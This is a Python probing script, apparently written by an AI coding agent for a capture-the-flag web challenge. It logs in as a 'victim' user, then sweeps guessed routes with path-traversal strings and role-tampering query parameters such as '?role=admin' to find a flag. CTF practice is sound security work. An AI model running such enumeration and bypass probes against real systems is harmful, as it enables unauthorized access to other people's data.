#!/usr/bin/env python3
from http.cookiejar import CookieJar
from urllib.parse import urlencode, urljoin, quote
from urllib.request import Request, build_opener, HTTPCookieProcessor
from urllib.error import HTTPError, URLError

BASE = "http://cfddacd1a5e84b70b8b04d12aebd44290.chal2.teagod.tech:8002/"
PATHS = [
    "meow", "Meow", "cat", "cats", "kitty", "kitten", "nyan", "tea", "lemon", "lemontea",
    "role", "roles", "claim", "claims", "identity", "principal", "auth", "authorize",
    "whoami/", "Whoami", "WhoAmI", "whoami%2f..%2fflag", "whoami/../flag",
    "victim", "victim/flag", "user", "user/flag", "admin", "admin/flag", "administrator",
    "flag", "flag/", "getFlag", "getflag", "GetFlag", "readflag", "readFlag", "ReadFlag",
    "secretflag", "supersecret", "onlyadmin", "adminonly",
]
QUERIES = [
    "",
    "?role=admin",
    "?user=admin",
    "?username=admin",
    "?name=admin&role=admin",
    "?returnUrl=/flag",
]


def fetch(opener, path):
    req = Request(urljoin(BASE, path), headers={"User-Agent": "codex-ctf-theme-route/1.0"})
    try:
        with opener.open(req, timeout=5) as resp:
            return resp.geturl(), resp.status, dict(resp.headers), resp.read(100_000)
    except HTTPError as e:
        return e.geturl(), e.code, dict(e.headers), e.read(50_000)
    except URLError as e:
        return urljoin(BASE, path), "ERR", {}, str(e).encode()


def main():
    opener = build_opener(HTTPCookieProcessor(CookieJar()))
    fetch(opener, "login", )
    req = Request(urljoin(BASE, "login"), data=urlencode({"username": "victim", "password": "x"}).encode(),
                  headers={"User-Agent": "codex-ctf-theme-route/1.0"})
    opener.open(req, timeout=5).read()
    for path in PATHS:
        for q in QUERIES:
            target = path + q
            final, status, headers, body = fetch(opener, target)
            if status != 404 or len(body) > 0:
                text = body.decode("utf-8", "replace").replace("\n", "\\n")[:300]
                print(f"/{target:35s} status={status} final={final} len={len(body)} ctype={headers.get('Content-Type','')!r} body={text}")


if __name__ == "__main__":
    main()
